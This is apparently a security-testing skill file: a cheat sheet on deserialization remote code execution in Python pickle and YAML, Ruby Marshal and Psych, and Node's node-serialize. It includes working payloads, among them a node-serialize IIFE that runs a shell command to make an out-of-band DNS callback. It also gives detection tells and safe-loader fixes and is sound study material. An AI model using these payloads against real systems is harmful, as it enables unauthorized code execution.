# Python · Ruby · Node/JS Deserialization

The dynamic-language trio. Here RCE is often a *one-liner* — `pickle` and `Marshal`
hand you code execution directly, and Node's `node-serialize` revives functions.
Legend: `‹…›` placeholder · `▸` technique · `⚑` gotcha · `★` high-signal. **Run RCE
only on authorized/lab targets; prove with an own-infra callback.**

---

## PYTHON

### pickle — `__reduce__` is RCE by design ★

`pickle` is a virtual machine. An object's `__reduce__()` returns `(callable, args)`
that `pickle.loads` **calls on load** — so a malicious pickle *is* an instruction to run
a function. No gadget hunting required.

```python
import pickle, os
class Exploit:
    def __reduce__(self):
        return (os.system, ('id',))          # lab/authorized; use a callback for proof
payload = pickle.dumps(Exploit())            # ship base64(payload)
# server side: pickle.loads(attacker_bytes)  → runs `id`
```
⚑ **Recognize:** opcodes end in `.` (STOP); `c` (GLOBAL — `cos\nsystem\n`), `R`
(REDUCE), `(`/`t` (tuple). Base64 tells: `gASV`(proto4), `gAWV`(proto5), `gAN`(proto2/3),
or ascii-ish proto-0 starting `(` / `cos`.
⚑ **Safe blind proof** (no command): a `__reduce__` returning a DNS resolve, e.g.
`(__import__('socket').gethostbyname, ('‹ID›.oast.site',))` — confirms deserialization
without running a shell command.

**▸ Hidden pickle sinks** (all call pickle under the hood):
`pickle.load/loads`, `cPickle`, `_pickle`, `joblib.load`, `pandas.read_pickle`,
`numpy.load(f, allow_pickle=True)`, `numpy .npy`/`.npz`, **PyTorch `torch.load`**
(uses pickle — a malicious `.pt`/`.ckpt` model = RCE), `dill`, `shelve`, `cloudpickle`.
⚑ **Celery / message queues** historically defaulted to the `pickle` serializer — a
queue you can write to = RCE on the worker.

**▸ Inspect safely with `pickletools`** (never `loads` an unknown pickle to inspect it):
```bash
python3 -I -m pickletools suspicious.pkl      # disassemble opcodes, no execution
```

### PyYAML — `yaml.load` without SafeLoader ★

`yaml.load(data)` (pre-5.1 default), `yaml.unsafe_load`, and `yaml.full_load` honor
Python-object tags → arbitrary calls.
```yaml
!!python/object/apply:os.system ["id"]
!!python/object/apply:subprocess.check_output [["id"]]
!!python/object/new:type [str, !!python/tuple [], {}]      # construction gadget
```
⚑ `yaml.safe_load` / `Loader=SafeLoader` blocks this — find the unsafe call. `full_load`
is *not* safe for untrusted input despite the reassuring name.

### Other Python formats

**▸ jsonpickle** — `jsonpickle.decode` honors `{"py/object": "...", "py/reduce": [...]}`
→ reaches `__reduce__`/arbitrary construction. Tell: JSON with `py/object`, `py/reduce`,
`py/type` keys.
**▸ `marshal`** — code-object serializer; a crafted code object runs on `exec`.
**▸ `ruamel.yaml`**, **PyYAML `python/object/apply`** variants, **`feedparser`/XML**.
⚑ Python has **no magic signing** — if the app trusts a pickle cookie/queue, you win.

---

## RUBY

### Marshal — `Marshal.load` on attacker bytes ★

Ruby's native binary serializer. Recognize: magic **`\x04\x08`**, base64 **`BAh`**. Then
a type byte: `o`(object), `[`(array), `{`(hash), `U`(user-defined w/ `marshal_load`),
`I`(ivar string). Any reachable `Marshal.load(params[...])` is the bug.

**▸ Universal RCE gadget chains (no app-specific deps) ★.** elttam published a chain
that turns a single `Marshal.load` into command execution using only RubyGems + core
classes — originally for **Ruby 2.x**, later a fresh **Ruby 3.3–4.0** universal chain.
These are the Ruby equivalent of "always-present" gadgets.
```
# Conceptual trigger path (generate with the published PoC, don't hand-type):
Gem::Requirement → Gem::Package::TarReader / Gem::Installer → kick-off via Hash key
hashing / to_s → method dispatch → Kernel#system / backtick
```
See [elttam — Ruby 2.x Universal RCE gadget](https://www.elttam.com/blog/ruby-deserialization),
[elttam — Ruby 4.0 universal chain](https://www.elttam.com/blog/ruby-4-0-universal-rce-deserialization-gadget-chain),
and [Trail of Bits — Marshal madness](https://blog.trailofbits.com/2025/08/20/marshal-madness-a-brief-history-of-ruby-deserialization-exploits/).

### YAML / Psych — `YAML.load` ★

Before Ruby 3.1, `YAML.load` == unsafe (Psych). Ruby-object tags instantiate classes:
```yaml
--- !ruby/object:Gem::Installer {}      # part of published RCE chains
--- !ruby/hash:Gadget {}
--- !ruby/struct ...
```
`YAML.load`/`Psych.load` on untrusted input reaches the same universal gadgets as
`Marshal`. ⚑ `YAML.safe_load` (or `YAML.load` in Ruby ≥3.1) blocks arbitrary classes
unless `permitted_classes`/`aliases:` is widened — look for the widened call.

### Other Ruby sinks

**▸ Oj** (`Oj.load` in default/`:object` mode) — JSON that revives Ruby objects via the
`^o`/`^c` keys → same gadget reach as Marshal.
**▸ ERB** — `ERB.new(tpl).result(binding)` on attacker template = SSTI→RCE
(`<%= system('id') %>`); often chained from a deserialized object whose `to_s` renders a
template.
**▸ `Rails`/ActiveSupport** — signed cookies fall if `secret_key_base` leaks;
`DeprecatedInstanceVariableProxy` is a known method-dispatch gadget (needs ActiveSupport).
See [GitHub Security Lab — Ruby unsafe deserialization](https://github.blog/security/vulnerability-research/execute-commands-by-sending-json-learn-how-unsafe-deserialization-vulnerabilities-work-in-ruby-projects/).

---

## NODE / JAVASCRIPT

Core `JSON.parse` is safe. The danger is libraries that **revive functions** or that
feed deserialized data into a `__proto__` merge.

### node-serialize — the IIFE trick ★

`node-serialize`'s `unserialize()` evaluates any value tagged `_$$ND_FUNC$$_`. Append
`()` to make it an **Immediately-Invoked Function Expression** that runs on deserialize:
```json
{"rce":"_$$ND_FUNC$$_function(){require('child_process').exec('nslookup ‹ID›.oast.site')}()"}
```
⚑ The trailing `()` is what fires it at load time (without it the function is only
defined). Base64/URL-encode for cookie transport. See
[OpsecX — Exploiting Node.js deserialization](https://opsecx.com/index.php/2017/02/08/exploiting-node-js-deserialization-bug-for-remote-code-execution/).

### Other JS sinks

**▸ funcster / serialize-to-js / cryo** — also deserialize functions; same class of bug.
**▸ `serialize-javascript`** — mainly an XSS/`</script>` concern, but mis-reviving is
possible.
**▸ Prototype pollution adjacency ★.** Deserializing attacker JSON into a recursive
`merge`/`extend`/`Object.assign` with `__proto__`/`constructor.prototype` keys pollutes
`Object.prototype`. That alone is not deserialization RCE, but it **chains**: a polluted
gadget property (`shell`, `NODE_OPTIONS`, template options, `child_process` opts) can
reach RCE or re-enable other sinks. Cross-reference the `prototype-pollution` skill when
built.
```json
{"__proto__":{"polluted":"yes","shell":"/proc/self/exe"}}
```

---

## Cross-language quick picker

| You control bytes going into… | Go straight to |
|-------------------------------|----------------|
| `pickle.loads` / `torch.load` / a Celery msg | pickle `__reduce__` (RCE) |
| `yaml.load` (Py) / `YAML.load` (Ruby) | object-tag construction |
| `Marshal.load` / `Oj.load` | elttam universal gadget |
| `node-serialize` / `funcster` | `_$$ND_FUNC$$_` IIFE |
| JSON into a recursive merge | prototype pollution → gadget |

## Key references

- [PayloadsAllTheThings — Insecure Deserialization](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Insecure%20Deserialization)
- [David Hamann — Python pickle RCE](https://davidhamann.de/2020/04/05/exploiting-python-pickle/)
- [elttam — Ruby deserialization](https://www.elttam.com/blog/ruby-deserialization) · [Trail of Bits — Marshal madness](https://blog.trailofbits.com/2025/08/20/marshal-madness-a-brief-history-of-ruby-deserialization-exploits/)
